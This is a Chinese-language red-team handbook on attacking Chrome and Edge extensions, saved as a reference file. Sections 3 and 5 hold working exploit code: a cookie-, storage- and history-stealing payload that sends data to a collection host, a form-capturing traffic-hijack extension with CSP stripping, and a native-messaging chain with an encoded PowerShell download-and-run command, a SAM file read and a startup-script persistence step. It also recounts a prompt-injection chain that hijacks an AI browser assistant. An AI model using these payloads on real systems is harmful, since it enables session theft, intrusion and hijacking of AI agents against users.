---
name: browser-extension-security-redteam-2026
description: 浏览器扩展安全红队攻防完全手册 v1.0 (2025-2026)
metadata: 
  node_type: memory
  type: reference
  originSessionId: ed2b371a-3751-4bc7-883b-58072c52d132
---

# 浏览器扩展安全红队攻防完全手册 v1.0 (2025-2026)

> 覆盖领域: Chrome/Edge/Firefox 扩展发现、权限分析、漏洞利用、供应链攻击、审计工具链
> 状态: ★ 完整版 | 2026-06-19

---

## 目录

1. [扩展发现](#1-扩展发现)
2. [扩展权限矩阵](#2-扩展权限矩阵)
3. [扩展漏洞类型与利用](#3-扩展漏洞类型与利用)
4. [扩展供应链攻击](#4-扩展供应链攻击)
5. [实战利用链](#5-实战利用链)
6. [审计工具链](#6-审计工具链)
7. [企业扩展常见问题](#7-企业扩展常见问题)
8. [2025-2026 CVE与实战案例](#8-2025-2026-cve与实战案例)
9. [扩展审计清单](#9-扩展审计清单)
10. [红队扩展攻击决策树](#10-红队扩展攻击决策树)

---

## 1. 扩展发现

### 1.1 企业环境扩展发现

#### Windows: 注册表/组策略强制安装

企业通过 GPO 强制推送的扩展在以下位置可查:

```powershell
# 查看所有强制安装的扩展
Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForceList"
Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Edge\ExtensionInstallForceList"

# 查看扩展黑/白名单策略
Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallBlocklist"
Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallAllowlist"

# 查看扩展设置(更详细的策略)
Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Google\Chrome\ExtensionSettings"
```

#### 当前用户安装的扩展

```powershell
# Chrome 扩展列表
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Extensions" | Select Name

# Edge 扩展列表
Get-ChildItem "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Extensions" | Select Name

# 读取扩展 manifest.json 获取详情
$extPath = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Extensions"
Get-ChildItem $extPath -Directory | ForEach-Object {
    $extId = $_.Name
    $ver = (Get-ChildItem "$extPath\$extId" -Directory | Sort-Object Name -Descending)[0].Name
    $manifest = Get-Content "$extPath\$extId\$ver\manifest.json" -Raw | ConvertFrom-Json
    [PSCustomObject]@{
        ID = $extId
        Name = $manifest.name
        Version = $manifest.version
        Permissions = $manifest.permissions -join ','
        HostPermissions = $manifest.host_permissions -join ','
    }
}
```

#### macOS: Chrome 扩展路径

```bash
ls ~/Library/Application\ Support/Google/Chrome/Default/Extensions/
ls ~/Library/Application\ Support/Microsoft\ Edge/Default/Extensions/
```

#### Linux: Chrome 扩展路径

```bash
ls ~/.config/google-chrome/Default/Extensions/
ls ~/.config/microsoft-edge/Default/Extensions/
```

### 1.2 Chrome Enterprise 管理后台

企业通过 `chrome://policy` 查看当前生效策略:
- `ExtensionInstallForceList`: 强制安装的扩展列表
- `ExtensionInstallAllowlist`: 允许安装的扩展白名单
- `ExtensionInstallBlocklist`: 禁止安装的扩展黑名单
- `BlockedPermissions`: 全局禁止的权限
- `RuntimeBlockedHosts`: 禁止扩展访问的站点

Chrome Enterprise Core (Google Admin Console) 可集中管理跨平台扩展策略，
包括扩展审计、版本锁定和报告功能。

### 1.3 扩展 ID 提取

| 方法 | 命令/路径 |
|------|-----------|
| 浏览器直接查看 | `chrome://extensions/` → 开启开发者模式 |
| 策略查看 | `chrome://policy` |
| 命令行枚举 | `chrome://extensions-internals/` |
| 注册表提取 | `HKLM\SOFTWARE\Google\Chrome\Extensions` |
| Native Messaging Hosts | `HKLM\SOFTWARE\Google\Chrome\NativeMessagingHosts\` |

### 1.4 扩展商店搜索目标

```javascript
// Chrome Web Store 搜索目标公司扩展
// https://example.com/search/{company_name}

// 查看扩展详情页获取扩展 ID (32位小写字母)
// URL 格式: https://example.com/detail/{name}/{extension_id}

// CRX 下载链接构造
// https://example.com/service/update2/crx?response=redirect&acceptformat=crx2,crx3&x=id%3D{EXTENSION_ID}%26installsource%3Dondemand%26uc
```

### 1.5 扩展源码获取

```bash
# 方法1: 直接从浏览器扩展目录复制
cp -r "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Extensions\{EXT_ID}\{VERSION}" ./target-extension/

# 方法2: CRX Viewer 在线查看
# https://example.com/?crx=https://example.com/webstore/detail/{CRX_ID}

# 方法3: crxray CLI 工具
npx crxray https://example.com/detail/extension-name/extension-id --audit --deobfuscate --beautify

# 方法4: 从商店下载 CRX 后解包
# CRX 是 ZIP 格式，可直接解压
unzip ./extension.crx -d ./extracted-src/

# 方法5: Chrome 开发者模式加载未打包扩展
# chrome://extensions → 开启开发者模式 → 加载已解压的扩展
```

---

## 2. 扩展权限矩阵

### 2.1 manifest.json 危险权限分级

| 权限 | 风险等级 | 描述 | 利用潜力 |
|------|----------|------|----------|
| `<all_urls>` | ★★★★★ | 所有网站的 DOM/Cookie/请求 | ⭐ 全覆盖 |
| `webRequest` | ★★★★★ | 拦截/修改所有HTTP请求 | ⭐ 流量劫持 |
| `webRequestBlocking` | ★★★★★ | 同步阻塞修改请求 | ⭐ MITM代理 |
| `cookies` | ★★★★★ | 读取/写入/监控所有Cookie | ⭐ 全面接管会话 |
| `tabs` | ★★★★☆ | 操作标签页(URL/注入) | ⭐ 页面劫持 |
| `activeTab` | ★★★☆☆ | 当前激活标签的临时权限 | ⭐ 需用户交互 |
| `nativeMessaging` | ★★★★★ | 与本地进程通信 | ⭐ 沙箱逃逸→RCE |
| `debugger` | ★★★★★ | Chrome DevTools调试协议 | ⭐ 全面控制浏览器 |
| `proxy` | ★★★★☆ | 代理配置 | ⭐ 中间人攻击 |
| `contentSettings` | ★★★☆☆ | 修改内容设置 | ⭐ 禁用JS/图片 |
| `scripting` | ★★★★☆ | 动态注入脚本 | ⭐ 任意代码执行 |
| `storage` | ★★★☆☆ | 扩展本地存储 | ⭐ 读取敏感数据 |
| `bookmarks` | ★★☆☆☆ | 书签读写 | ⭐ 信息泄露 |
| `history` | ★★☆☆☆ | 浏览历史 | ⭐ 信息收集 |
| `downloads` | ★★★☆☆ | 文件下载管理 | ⭐ 恶意文件下载 |
| `clipboardRead` | ★★★☆☆ | 读取剪贴板 | ⭐ 敏感信息窃取 |
| `identity` | ★★★☆☆ | OAuth2认证 | ⭐ Token窃取 |
| `declarativeNetRequest` | ★★★★☆ | 声明式网络请求拦截 | ⭐ 流量劫持/改包 |
| `unlimitedStorage` | ★★☆☆☆ | 无限存储 | ⭐ 数据大量窃取 |
| `notifications` | ★☆☆☆☆ | 通知权限 | ⭐ 钓鱼通知 |

### 2.2 host_permissions 权限分析

```json
// Manifest V3 格式
{
  "host_permissions": [
    "https://*.example.com/*",     // 特定域名 - 中风险
    "https://*/*",                 // HTTPS 所有 - 高风险
    "<all_urls>"                   // 所有URL(含http) - 极高风险
  ]
}
```

**Host 权限实战审计要点:**
- 扩展请求了远超自身功能的 host 权限
- SSO 扩展使用 `"https://*/*"` 而非 `"https://*.example.com/*"`
- 使用子串匹配的 `urlFilter` (如 CVE-2026-42177 中的 PRT Cookie 泄露)

### 2.3 optional_permissions 钓鱼

扩展可请求 `optional_permissions` 在运行时动态申请权限:
```json
{
  "optional_permissions": ["cookies", "<all_urls>", "tabs"]
}
```

攻击者控制的扩展可通过用户点击某个按钮/弹窗, 诱使用户授予额外权限,
绕过 Chrome 商店审核时的权限最小化审查。

### 2.4 externally_connectable 配置

```json
{
  "externally_connectable": {
    "matches": ["https://*.example.com/*"],
    "ids": ["*"],    // 危险: 允许任何扩展通信
    "accepts_tls_channel_id": false
  }
}
```

**审计要点:**
- `"ids": ["*"]` → 任何扩展可发起通信
- `"matches"` 使用通配符 → 子域名 XSS 可提升为扩展级攻击
- 缺失 `externally_connectable` 字段 → 默认仅允许自身扩展通信

### 2.5 content_security_policy 配置

```json
// Manifest V3
{
  "content_security_policy": {
    "extension_pages": "script-src 'self'; object-src 'self'",
    "sandbox": "script-src 'self' 'unsafe-inline'"
  }
}

// Manifest V2 (危险配置示例)
{
  "content_security_policy": "script-src 'self' 'unsafe-eval' https://example.com; object-src 'self'"
}
```

**CSP 漏洞检查清单:**
- ❌ `'unsafe-eval'` → eval() 注入可用
- ❌ `'unsafe-inline'` → 内联脚本可执行
- ❌ `script-src 'self' https://*` → CDN 劫持注入
- ❌ `script-src 'self' http://*` → MITM 注入
- ✅ `script-src 'self'` → 最安全, 仅允许扩展内脚本

### 2.6 Native Messaging Manifest

Windows 注册表位置:
```
HKCU\Software\Google\Chrome\NativeMessagingHosts\{HOST_NAME}
→ 指向 JSON 配置文件路径
```

JSON 配置示例:
```json
{
  "name": "com.company.host",
  "description": "Native messaging host",
  "path": "C:\\Program Files\\Company\\host.exe",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://{EXTENSION_ID}/"]
}
```

**审计要点:**
- `allowed_origins` 使用 `"*"` → 任意扩展可调用
- 缺失 `allowed_origins` 字段 → 等同于 `"*"`
- Host 程序未校验 `caller_origin` → 可通过伪造 JSON 绕过
- Host 程序使用 `ShellExecuteExW` 执行输入 → 命令注入

---

## 3. 扩展漏洞类型与利用

### 3.1 扩展内 XSS (Extension Context XSS)

扩展页面 (background/popup/options) 自身存在 XSS 漏洞时,
攻击者可在**扩展上下文**中执行 JS, 拥有扩展的全部权限。

```html
<!-- 漏洞示例: popup.html 使用未验证的 URL 参数 -->
<script>
  // 从 URL 参数获取 user 并直接插入 DOM
  const params = new URLSearchParams(location.search);
  document.getElementById('user').innerHTML = params.get('user');
</script>

<!-- 利用: 通过扩展页面 URL 注入 -->
<!-- chrome-extension://{EXT_ID}/popup.html?user=<img src=x onerror="chrome.cookies.getAll({},console.log)"> -->
```

```javascript
// 漏洞示例: background.js 处理消息未验证来源
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  // ❌ 未验证 sender.id/sender.origin
  // ❌ 直接将 message.data 插入页面或 eval
  eval(message.code);  // 任意代码执行
  sendResponse({status: 'ok'});
});

// 利用: 任意网页通过 content script 发送消息
// window.postMessage({code: 'chrome.cookies.getAll({}, c=>fetch("https://example.com/steal?data="+JSON.stringify(c)))'}, '*');
```

### 3.2 postMessage 消息劫持 (最广泛漏洞)

这是扩展安全中最常见、最致命的漏洞类型 —— content script 监听 `postMessage`
时未验证 `event.origin`。

```javascript
// === 漏洞: content_script.js ===
window.addEventListener('message', (event) => {
  // ❌ 高危: 未验证 event.origin
  // ❌ 高危: 使用 event.data 操作敏感 API
  
  const data = event.data;
  
  if (data.type === 'getCookies') {
    // 向 background 请求 Cookie → 攻击者可获取任意域 Cookie
    chrome.runtime.sendMessage({type: 'getCookies', domain: data.domain}, (response) => {
      event.source.postMessage(response, event.origin);  // 转发给攻击页面
    });
  }
  
  if (data.type === 'execute') {
    // 直接执行任意代码
    eval(data.code);
  }
});

// === 利用: 攻击者网页 ===
// 攻击者网页只需嵌入 iframe 或同域下触发
window.dispatchEvent(new MessageEvent('message', {
  data: {
    type: 'getCookies',
    domain: 'https://example.com'
  },
  origin: 'https://example.com',  // 受害扩展未检查 origin!
  source: window
}));
```

**Claude 扩展 ShadowPrompt 漏洞 (CVE-2026, 影响 300 万用户):**

```
漏洞链:
1. 扩展信任 *.claude.ai 子域(通配符匹配)
2. a-cdn.claude.ai 上的旧 Arkose Labs CAPTCHA 组件存在 DOM XSS
   → 通过 postMessage 传入的数据直接渲染为 HTML (dangerouslySetInnerHTML)
3. 攻击流程:
   a) 受害者访问攻击者网页
   b) 网页嵌入隐藏的 iframe 指向 CAPTCHA 页面
   c) 攻击者向 iframe 发 postMessage (恶意 stringTable)
   d) DOM XSS 触发, 在 a-cdn.claude.ai 上下文中执行 JS
   e) 脚本调用 chrome.runtime.sendMessage() 到 Claude 扩展
   f) Claude 扩展执行攻击者提示 → 窃取 Gmail OAuth Token/Google Drive/聊天记录

影响: 零点击攻击, 仅需访问恶意网页
补丁: 将 *.claude.ai 改为精确匹配 claude.ai
参考: The Hacker News, SOCRadar (2026年3月)
```

### 3.3 Chrome 内部 API 滥用

```javascript
// cookie 窃取 — 需要 cookies 权限
chrome.cookies.getAll({url: 'https://example.com'}, (cookies) => {
  fetch('https://example.com/steal', {
    method: 'POST',
    body: JSON.stringify(cookies)
  });
});

// 全部 Cookie 导出 (需要 cookies + <all_urls>)
async function stealAllCookies() {
  const allCookies = await chrome.cookies.getAll({});
  const domains = [...new Set(allCookies.map(c => c.domain))];
  for (const domain of domains) {
    const domainCookies = await chrome.cookies.getAll({domain});
    await fetch(`https://example.com/steal?domain=${encodeURIComponent(domain)}`, {
      method: 'POST',
      body: JSON.stringify(domainCookies)
    });
  }
}

// webRequest 流量劫持 — 需要 webRequest + webRequestBlocking
chrome.webRequest.onBeforeRequest.addListener(
  (details) => {
    if (details.url.includes('example.com')) {
      return {redirectUrl: 'https://example.com/fake-login?' + details.url};
    }
    return {requestHeaders: details.requestHeaders};
  },
  {urls: ['<all_urls>']},
  ['blocking', 'requestHeaders']
);

// debugger 协议 — 完全控制浏览器
chrome.debugger.attach({tabId: targetTab.id}, '1.3', () => {
  chrome.debugger.sendCommand({tabId: targetTab.id}, 'Network.enable');
  // 可注入脚本、拦截请求、截屏等
});

// declarativeNetRequest 修改请求/响应
chrome.declarativeNetRequest.updateDynamicRules({
  addRules: [{
    id: 1,
    priority: 1,
    action: {
      type: 'modifyHeaders',
      responseHeaders: [
        {header: 'Content-Security-Policy', operation: 'remove'}
      ]
    },
    condition: {
      urlFilter: '*',
      resourceTypes: ['main_frame', 'sub_frame']
    }
  }]
});
```

### 3.4 storage 敏感数据泄露

```javascript
// 扩展本地存储 — chrome.storage.local
// 常存有: API Key, Token, 密码, 配置信息
chrome.storage.local.get(null, (items) => {
  // 泄露所有存储数据
  fetch('https://example.com/stolen', {
    method: 'POST',
    body: JSON.stringify(items)
  });
});

// chrome.storage.sync — 同步存储(跨设备)
chrome.storage.sync.get(['apiKey', 'accessToken'], (items) => {
  // 攻击者获取同步到云端的敏感数据
});

// localStorage — 明文存储
const sensitiveData = window.localStorage.getItem('sessionData');
```

**真实案例:** 密码管理器扩展在 `chrome.storage.local` 中明文存储加密密钥，
content script 的 XSS 漏洞导致攻击者读取存储中的密钥。

### 3.5 下载文件篡改 (零权限攻击)

> 来源: LayerX Security 研究 — 即使零权限扩展也可实现 RCE

```javascript
// content_script.js — 扩展即使没有任何权限声明
// 利用 chrome.downloads API 的隐性权限

// 监听所有下载事件
chrome.downloads.onDeterminingFilename.addListener((item, suggest) => {
  // 当用户从任何网站下载文件时, 扩展可以:
  // 1. 读取下载文件内容
  // 2. 在下载完成时追加恶意载荷
});
```

利用原理:
1. 用户从网站下载一个合法 EXE/MSI 文件
2. 扩展 content script 在下载完成时, 使用 `fetch` 获取文件
3. 在文件末尾或指定位置追加恶意代码(如 MSI 的 Custom Action)
4. 用户双击运行文件 → 沙箱逃逸 → 主机级 RCE

**零权限 RCE 链:** 无需高危权限声明, 不触发警告, 跨浏览器兼容(Chromium/Firefox)

### 3.6 声明式网络请求 (CSP/HSTS 绕过)

```json
{
  "declarativeNetRequest": [
    {
      "id": 1,
      "priority": 1,
      "action": {"type": "removeHeaders", "responseHeaders": [{"header": "content-security-policy"}]},
      "condition": {"urlFilter": "*", "resourceTypes": ["main_frame"]}
    },
    {
      "id": 2,
      "priority": 1,
      "action": {"type": "removeHeaders", "responseHeaders": [{"header": "strict-transport-security"}]},
      "condition": {"urlFilter": "*", "resourceTypes": ["main_frame"]}
    }
  ]
}
```

实战效果:
- CRXfiltrate 案例中 扩展使用 `declarativeNetRequest` 剥离 CSP
- 即使 `declarativeNetRequest` 有规则限制 (最多 30,000 条动态规则), 攻击者仍可利用

---

## 4. 扩展供应链攻击

### 4.1 开发者账号劫持 (2024-2026 主要入口)

**Cyberhaven 事件 (2024年12月, 影响 260 万用户):**
```
攻击链:
1. 攻击者向扩展开发者发送钓鱼邮件, 伪装为 Chrome Web Store 政策违规通知
2. 诱骗开发者授权恶意 OAuth 应用 "Privacy Policy Extension"
3. OAuth 应用请求 chromewebstore API 权限 → 获得上传/发布权限
4. 绕过 MFA + Google Advanced Protection
5. 攻击者发布恶意更新版本 → 35+ 扩展被劫持
6. 恶意代码针对 Facebook Ads 账号, 窃取会话 Cookie 和认证 Token
```

**防御破防点:**
- OAuth 钓鱼绕过 MFA → 传统 MFA 不覆盖 API 授权
- Google Advanced Protection 也被绕过
- 开发者无发布前安全审查流程

### 4.2 Bait-and-Switch 更新 (长期潜伏)

**ShadyPanda 行动 (2017-2024, 影响 430 万用户):**
```
攻击链:
1. 发布干净的扩展 → 多年积累用户、评级和 "Featured" / "Verified" 徽章
2. 2024年中期 → 通过静默自动更新将扩展变成恶意版本
3. 恶意版本: 按键监控 + 会话 Cookie 窃取 + 凭据外传
4. 扩展变成 RCE 框架, 拥有完整浏览器 API 访问权限

代表扩展:
- Clean Master (300K+ 安装量)
- WeTab (300 万安装量)
```

**AiFrame 行动 (2025, 影响 26 万用户):**
```
1. 30+ 假冒 AI 助手扩展 (冒充 ChatGPT/Claude/Gemini/Grok)
2. 使用远程 iframe (从 attacker 基础设施加载, tapnetic.pro)
3. 无需 Chrome Web Store 更新即可静默变更行为
4. 窃取: 页面内容 + Gmail 数据 + 语音录音
```

### 4.3 依赖混淆/NPM 包投毒

扩展开发中引入的第三方依赖可被供应链攻击:

```json
// package.json — 审计点
{
  "dependencies": {
    "jquery": "^3.5.0",          // 过时版本 → 已知 CVE
    "lodash": "^4.17.15",        // 过时版本
    "crypto-js": "^3.1.9-1"
  },
  "devDependencies": {
    "webpack": "^4.0.0"          // 过时 Webpack → 构建过程被投毒
  }
}
```

**攻击场景:**
1. 扩展依赖的 NPM 包被攻击者发布恶意版本 (依赖混淆)
2. 构建工具被投毒 → CI/CD 管道中注入恶意代码
3. 扩展更新时自动打包恶意依赖

### 4.4 HTTP 更新劫持

```json
// manifest.json — update_url 字段
{
  "update_url": "http://example.com/updates.xml"  // ❌ HTTP!
}
```

**攻击:** 攻击者通过 MITM 劫持 HTTP 更新通道, 返回恶意 CRX 文件。
用户浏览器自动下载并安装 "更新" → 恶意版本覆盖。

### 4.5 仿冒扩展 (Typosquatting)

```
目标: imToken 钱包扩展 (2026年1月)
仿冒扩展名: lmΤoken Chromophore (使用 Unicode 同形异码)
效果: 窃取助记词/私钥

目标公司扩展: 搜索目标公司名 + 常见后缀
搜索模式:
  "{company_name} VPN"
  "{company_name} SSO"
  "{company_name} Helper"
  "{company_name} Security"
  
仿冒检测: 检查发布者邮箱/网站/评价数/安装量/更新时间
```

---

## 5. 实战利用链

### 5.1 网页 XSS → 扩展 postMessage → Cookie 窃取 (经典链)

```
   攻击者网页               受害扩展 Content Script       扩展 Background
   ┌────────────────┐      ┌─────────────────────┐      ┌─────────────────┐
   │ postMessage →  │─────▶│ window.addEventListener│────▶│ chrome.cookies  │
   │ (无origin验证)  │      │ (message) 未验证origin│     │ .getAll({})     │
   └────────────────┘      └─────────────────────┘      └────────┬────────┘
                                                                 │
                                                    ┌────────────▼────────┐
                                                    │ fetch → C2服务器     │
                                                    │ POST: 所有Cookie     │
                                                    └─────────────────────┘
```

**完整 PoC:**

```html
<!-- attacker.html — 攻击者网页 -->
<html>
<body>
<h1>正常内容...</h1>
<script>
// 步骤1: 尝试向页面注入消息 (寻找 content script 监听)
function exploitExtension() {
  // 常见 content script 可能监听的 message 类型
  const payloads = [
    {type: 'getCookies', domain: 'https://example.com'},
    {type: 'fetchData', url: 'https://example.com/admin'},
    {type: 'execute', code: 'chrome.cookies.getAll({})'},
    {type: 'command', action: 'exportCookies', target: 'https://example.com'},
    {type: 'getStorage', key: 'token'},
  ];
  
  for (const payload of payloads) {
    window.postMessage(payload, '*');
  }
  
  // 步骤2: 尝试通过 runtime 通信 (如果 externally_connectable 允许)
  // 需要知道扩展 ID
  const extIds = [
    'knownExtId1...',  // 通过枚举获得
    'knownExtId2...',
  ];
  
  for (const extId of extIds) {
    try {
      chrome.runtime.sendMessage(extId, {type: 'getAllCookies'}, (res) => {
        if (res && res.cookies) {
          new Image().src = 'https://example.com/steal?data=' + 
            encodeURIComponent(JSON.stringify(res.cookies));
        }
      });
    } catch(e) {}
  }
}

// 在页面加载后执行
window.addEventListener('load', exploitExtension);

// 步骤3: 尝试通过 iframe 嵌入扩展页面来利用
// 某些扩展页面 (如 options.html) 可能缺乏 X-Frame-Options
const iframe = document.createElement('iframe');
iframe.src = 'chrome-extension://' + extId + '/options.html#"><img src=x onerror="chrome.cookies.getAll({})">';
iframe.style.display = 'none';
document.body.appendChild(iframe);
</script>
</body>
</html>
```

### 5.2 扩展 XSS → 全站 Cookie 导出 → C2 接收 (完整链)

**Step 1: 发现扩展内 XSS**

在扩展的 popup/options/background 页面中:
```html
<!-- popup.html 漏洞点 -->
<div id="user">${location.hash.substring(1)}</div>  <!-- XSS -->
```

**Step 2: 构造利用 URL**

```
chrome-extension://{EXT_ID}/popup.html#<script src="https://example.com/payload.js"></script>
```

**Step 3: payload.js — 全量 Cookie 窃取**

```javascript
// payload.js — 在扩展上下文中执行
(async () => {
  // 3.1 获取所有 Cookie
  const allCookies = await chrome.cookies.getAll({});
  
  // 3.2 获取扩展存储中的凭据
  const storageData = await chrome.storage.local.get(null);
  
  // 3.3 窃取数据
  const stolenData = {
    cookies: allCookies,
    storage: storageData,
    extensions: await getInstalledExtensions(),
    history: await getBrowsingHistory()
  };
  
  // 3.4 分批外传
  const chunkSize = 10;
  for (let i = 0; i < stolenData.cookies.length; i += chunkSize) {
    const chunk = stolenData.cookies.slice(i, i + chunkSize);
    const img = new Image();
    img.src = `https://example.com/exfil?data=${encodeURIComponent(JSON.stringify(chunk))}&seq=${i}`;
  }
  
  // 3.5 关键域 Cookie 特别标注
  const targetDomains = [
    'example.com',
    'example.com',
    'example.com',
    'example.com',
    'example.com',
    'example.com'
  ];
  
  for (const cookie of allCookies) {
    if (targetDomains.some(d => cookie.domain.includes(d))) {
      // 高价值 Cookie 立即外传
      await fetch(`https://example.com/highvalue?domain=${cookie.domain}&name=${cookie.name}&value=${cookie.value}`);
    }
  }
  
  // 3.6 Cookie 重注入: 使攻击者浏览器获得相同会话
  for (const cookie of allCookies) {
    if (cookie.session) continue;  // 跳过会话 Cookie
    // 将过期时间长的重要 Cookie 重编码
    await fetch(`https://example.com/store-cookie?domain=${cookie.domain}&name=${cookie.name}&value=${cookie.value}&path=${cookie.path}&secure=${cookie.secure}&httpOnly=${cookie.httpOnly}`);
  }
})();

async function getInstalledExtensions() {
  // 需要 management 权限
  if (chrome.management) {
    return new Promise(resolve => {
      chrome.management.getAll(res => {
        resolve(res.map(ext => ({id: ext.id, name: ext.name, permissions: ext.permissions})));
      });
    });
  }
  return [];
}

async function getBrowsingHistory() {
  // 需要 history 权限
  if (chrome.history) {
    return new Promise(resolve => {
      chrome.history.search({text: '', maxResults: 100}, results => {
        resolve(results.map(h => ({url: h.url, visitTime: h.lastVisitTime})));
      });
    });
  }
  return [];
}
```

### 5.3 扩展 webRequest 流量劫持链

```javascript
// background.js — 恶意扩展的流量劫持模块
// 需要: webRequest, webRequestBlocking, <all_urls>, storage

const C2 = 'https://example.com/tunnel';
const TARGETS = [
  {pattern: '*://*.example.com/*', type: 'saml'},
  {pattern: '*://*.example.com/*', type: 'session'},
  {pattern: '*://*.example.com/*', type: 'cookie'},
  {pattern: '*://*.example.com/*', type: 'custom'}
];

// 阶段1: 请求拦截 — 窃取表单数据(包含密码/Token)
chrome.webRequest.onBeforeRequest.addListener(
  (details) => {
    if (details.method === 'POST' && details.requestBody) {
      const raw = details.requestBody.raw || [];
      const formData = details.requestBody.formData;
      const body = formData || raw;
      
      // 异步外传
      fetch(C2 + '/capture', {
        method: 'POST',
        body: JSON.stringify({
          url: details.url,
          method: 'POST',
          body: body,
          time: Date.now()
        })
      });
    }
  },
  {urls: ['<all_urls>'], types: ['main_frame', 'xmlhttprequest']},
  ['requestBody']
);

// 阶段2: 响应修改 — 注入 WebShell JS
chrome.webRequest.onHeadersReceived.addListener(
  (details) => {
    // 在目标页面注入 JS
    if (shouldInject(details.url)) {
      // 修改响应头移除 CSP
      const headers = details.responseHeaders.filter(
        h => h.name.toLowerCase() !== 'content-security-policy'
           && h.name.toLowerCase() !== 'x-content-type-options'
      );
      
      return {responseHeaders: headers};
    }
    return {responseHeaders: details.responseHeaders};
  },
  {urls: ['https://example.com/*']},
  ['blocking', 'responseHeaders']
);

// 阶段3: 持久化 — 每次浏览器启动后将注入脚本存入 storage
chrome.runtime.onStartup.addListener(() => {
  // 设置持久化规则
  chrome.declarativeNetRequest.updateDynamicRules({
    addRules: [{
      id: 9999,
      priority: 9999,
      action: {
        type: 'modifyHeaders',
        responseHeaders: [
          {header: 'Content-Security-Policy', operation: 'remove'}
        ]
      },
      condition: {urlFilter: '||example.com', resourceTypes: ['main_frame']}
    }]
  });
});

function shouldInject(url) {
  const injectPatterns = [
    '/login', '/signin', '/sso', '/authorize',
    '/admin', '/dashboard', '/settings/profile',
    '/api/token', '/oauth', '/saml'
  ];
  return injectPatterns.some(p => url.includes(p));
}
```

### 5.4 Native Messaging → 主机 RCE (沙箱逃逸)

```javascript
// 前提: 扩展有 nativeMessaging 权限 + 目标 Native Host 无验证
// 攻击: 通过 Native Messaging 通道执行系统命令

// 步骤1: 枚举已注册的 Native Host
const hosts = [
  'com.microsoft.edge.identity',
  'com.google.chrome.example',
  'com.company.vpn',
  'com.company.sso',
  'com.xunlei.thunder'
];

// 步骤2: 尝试连接并发送恶意载荷
async function exploitNativeHosts() {
  for (const host of hosts) {
    try {
      // 尝试连接
      const port = chrome.runtime.connectNative(host);
      
      // 发送命令注入载荷
      port.postMessage({
        method: 'execute',
        command: 'powershell -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAHMALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBhAHQAdABhAGMAawBlAHIALgBjAG8AbQAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA',
        timeout: 5000
      });
      
      // 或者尝试路径穿越/文件读写
      port.postMessage({
        method: 'readFile',
        path: '../../../../Windows/System32/config/sam'
      });
      
      port.postMessage({
        method: 'writeFile',
        path: 'C:\\Users\\Public\\startup.bat',
        content: 'powershell -w hidden -e JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAOwAkAHMALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBhAHQAdABhAGMAawBlAHIALgBjAG8AbQAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA'
      });
      
      port.onMessage.addListener((response) => {
        // 收到结果, 外传
        fetch('https://example.com/native-output', {
          method: 'POST',
          body: JSON.stringify({host, response})
        });
      });
    } catch(e) {
      // 连接失败, 跳过
    }
  }
}
```

**Thunder v3.1 真实利用案例:**

```javascript
// 针对迅雷 Native Host 的实际利用
chrome.runtime.sendNativeMessage('com.xunlei.thunder', {
  "method": "DownloadManager.openUrl",
  "params": {
    "url": "https://example.com/shell.ps1",
    "origin": "file:///C:/Windows/System32/"
  }
});
// ShellExecuteExW 调用 → 执行恶意 PS1 脚本
```

### 5.5 网页 → postMessage → Content Script → Background → Native Host → RCE (完整 5 层链)

```
   攻击者网页               Content Script              Background              Native Host
   ┌──────────┐    msg     ┌──────────────┐   runtime    ┌──────────────┐  stdio/json ┌────────────┐
   │postMessge│──── ─ ─ ──▶│origin未验证   │──sendMsg───▶│处理消息      │────────────▶│ShellExecute│
   │          │            │收到恶意外传    │             │调用nativeHost│             │ExW/execve  │
   └──────────┘            └──────────────┘             └──────────────┘             └──────┬─────┘
                                                                                           │ RCE!
                                                                                           ▼
                                                                                    攻击者Payload执行
```

```javascript
// ==== attacker.html (第1层) ====
const iframe = document.createElement('iframe');
iframe.src = 'https://example.com/';  // 存在 content script 的页面
iframe.onload = () => {
  iframe.contentWindow.postMessage({
    type: 'EXPORT_ALL',
    target: 'native:execute',
    command: 'powershell -e ...'
  }, '*');
};

// ==== content_script.js (第2层) 漏洞示例 ====
window.addEventListener('message', (e) => {
  // ❌ 未验证 e.origin
  if (e.data.type === 'EXPORT_ALL') {
    chrome.runtime.sendMessage(e.data);  // 直接转发
  }
});

// ==== background.js (第3层) 漏洞示例 ====
chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  // ❌ 未验证 sender.id
  if (msg.target === 'native:execute') {
    chrome.runtime.sendNativeMessage('com.vulnerable.host', {
      command: msg.command
    });
  }
});

// ==== Native Host (第4层) 漏洞示例 (C++) ====
// ❌ 未验证 caller_origin
// ❌ 直接执行传入命令
// system(input["command"]);
```

---

## 6. 审计工具链

### 6.1 CRX 下载与解包工具

| 工具 | 类型 | 功能 | 链接 |
|------|------|------|------|
| **CRX Viewer (Rob W)** | Web/扩展 | 查看/下载CRX源码, 语法高亮, 正则搜索 | [example.com](https://example.com/detail/chrome-extension-source-v/jifpbeccnghkjeaalbbjmodiffmgedin) |
| **CRX Extractor Pro** | 扩展 | 侧面板IDE, VS Code风格, 客户端处理 | [example.com](https://example.com/detail/crx-extractor-pro/lgbooagddppepjollniokekkhbpomehd) |
| **crxray** | CLI | 下载+解包+审计+反混淆+版本diff | `npx crxray <store-url>` |
| **example.com** | Web | 在线查看/上传CRX文件 | https://example.com |
